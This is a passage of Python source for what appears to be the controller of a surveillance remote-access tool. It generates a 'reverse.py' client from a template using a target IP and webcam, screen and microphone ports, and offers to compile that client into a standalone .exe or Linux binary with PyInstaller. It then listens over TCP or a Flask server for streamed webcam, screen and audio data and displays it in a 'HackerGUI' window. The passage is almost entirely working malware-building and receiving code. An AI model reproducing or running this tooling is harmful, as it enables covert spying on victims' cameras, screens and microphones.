        content = (REVERSE_TCP_TEMPLATE
                   .replace("__TARGET_IP__", cfg["target_ip"])
                   .replace("__WEBCAM_PORT__", str(cfg["webcam_port"]))
                   .replace("__SCREEN_PORT__", str(cfg["screen_port"]))
                   .replace("__MIC_PORT__", str(cfg["mic_port"])))

    out_path = os.path.join(os.getcwd(), "reverse.py")
    try:
        with open(out_path, "w", encoding="utf-8") as f:
            f.write(content)
        if sys.platform != "win32":
            os.chmod(out_path, 0o755)
        print(f"\n[+] Client script generated: {out_path}")
        return out_path
    except Exception as e:
        print(f"[!] Failed to write {out_path}: {e}")
        sys.exit(1)

# CLI build option
def ask_build_option():
    print("\n" + "═" * 50)
    print("  BUILD STANDALONE EXECUTABLE")
    print("═" * 50)
    print("  [1] Yes – .exe  (Windows)")
    print("  [2] Yes – .bin  (Linux/Unix)")
    print("  [3] No  – keep reverse.py only")
    while True:
        c = input("  Choose [1/2/3]: ").strip()
        if c == "1":
            return "exe"
        if c == "2":
            return "bin"
        if c == "3":
            return None
        print("[!] Enter 1, 2 or 3.")

def build_executable(script_path, fmt):
    is_windows = sys.platform == "win32"

    if fmt == "exe" and not is_windows:
        print("\n[!] PyInstaller cannot cross-compile.")
        print("    To produce a Windows .exe, run this builder on Windows.")
        print("    Skipping build.")
        return None

    if fmt == "bin" and is_windows:
        print("\n[!] PyInstaller cannot cross-compile.")
        print("    To produce a Linux .bin, run this builder on Linux.")
        print("    Skipping build.")
        return None

    if not shutil.which("pyinstaller"):
        print("\n[!] PyInstaller is not installed.")
        print("    Install it with: pip install pyinstaller")
        return None

    print(f"\n[*] Building {fmt} with PyInstaller…")
    cmd = ["pyinstaller", "--onefile", "--clean", script_path]
    print(f"    Command: {' '.join(cmd)}")

    try:
        result = subprocess.run(cmd)
        if result.returncode != 0:
            print(f"[!] PyInstaller failed (exit code {result.returncode})")
            return None
    except Exception as e:
        print(f"[!] Build error: {e}")
        return None

    base = os.path.splitext(os.path.basename(script_path))[0]
    ext = ".exe" if is_windows else ""
    output = os.path.join("dist", base + ext)

    if os.path.exists(output):
        print(f"\n[+] Built successfully: {output}")
        return output
    print(f"[!] Expected output not found: {output}")
    return None


def main():
    global _router, gui, http_port

    signal.signal(signal.SIGINT, signal.SIG_DFL)

    receivers = []
    router = None
    audio_player = None

    try:
        protocol = choose_protocol()
        cfg = collect_connection_info(protocol)

        router = CallbackRouter()
        _router = router

        # Start audio playback NOW so mic audio during the 5s detection
        # window is also played (not just visualized).
        mic_enabled = (protocol == "http") or (cfg.get("mic_port", 0) > 0)
        if mic_enabled:
            audio_player = AudioPlayer(samplerate=16000, channels=1)
            audio_player.start()
            router.audio_player = audio_player

        # Start receivers / Flask BEFORE the builder so we can detect
        # an already-connected client.
        if protocol == "tcp":
            receivers = [
                StreamReceiver(cfg["webcam_port"], "Webcam", router.on_webcam),
                StreamReceiver(cfg["screen_port"], "Screen Mirror", router.on_screen),
            ]
            if cfg["mic_port"] > 0:
                receivers.append(
                    StreamReceiver(cfg["mic_port"], "Microphone",
                                   router.on_mic, decode=False)
                )
            for r in receivers:
                threading.Thread(target=r.run, daemon=True).start()
        else:
            http_port = cfg["http_port"]
            threading.Thread(target=run_flask, daemon=True).start()

        print("\n[*] Listening for existing streams (5 seconds)…")
        time.sleep(5)

        skip_build = False
        if router.total_frames() > 0:
            with router.lock:
                counts = dict(router.counts)
            print(f"\n[+] Stream detected! webcam={counts['webcam']} "
                  f"screen={counts['screen']} mic={counts['mic']}")
            ans = input("    Skip build and connect to stream? [Y/n]: ").strip().lower()
            if ans in ("", "y", "yes"):
                skip_build = True
                print("[*] Skipping build.")

        if not skip_build:
            if not confirm_config(protocol, cfg):
                print("[!] Aborted.")
                for r in receivers:
                    r.stop()
                if audio_player:
                    audio_player.stop()
                sys.exit(0)

            reverse_path = generate_reverse_py(protocol, cfg)
            fmt = ask_build_option()
            if fmt:
                build_executable(reverse_path, fmt)

    except KeyboardInterrupt:
        print("\n[!] Aborted by user.")
        for r in receivers:
            r.stop()
        if audio_player:
            audio_player.stop()
        sys.exit(0)
    except SystemExit:
        raise
    except Exception as e:
        print(f"[!] Error: {e}")
        for r in receivers:
            r.stop()
        if audio_player:
            audio_player.stop()
        sys.exit(1)

    # Restore graceful stop_event handler
    signal.signal(signal.SIGINT, signal_handler)

    root = tk.Tk()
    gui = HackerGUI(root)
    router.attach_gui(gui)

    if protocol == "tcp":
        print(f"[*] TCP receivers listening on ports "
              f"{cfg['webcam_port']} (webcam), {cfg['screen_port']} (screen)"
              + (f", {cfg['mic_port']} (mic)" if cfg['mic_port'] > 0 else ", mic disabled"))
    else:
        print(f"[*] Flask server running on http://0.0.0.0:{http_port}")

    print("[*] Press CTRL+C to exit.")

    try:
        root.mainloop()
    except KeyboardInterrupt:
        pass
    finally:
        stop_event.set()
        for r in receivers:
            r.stop()
        if audio_player:
            audio_player.stop()
        print("[*] Server stopped.")
        sys.exit(0)


if __name__ == "__main__":
    banner()
    main()
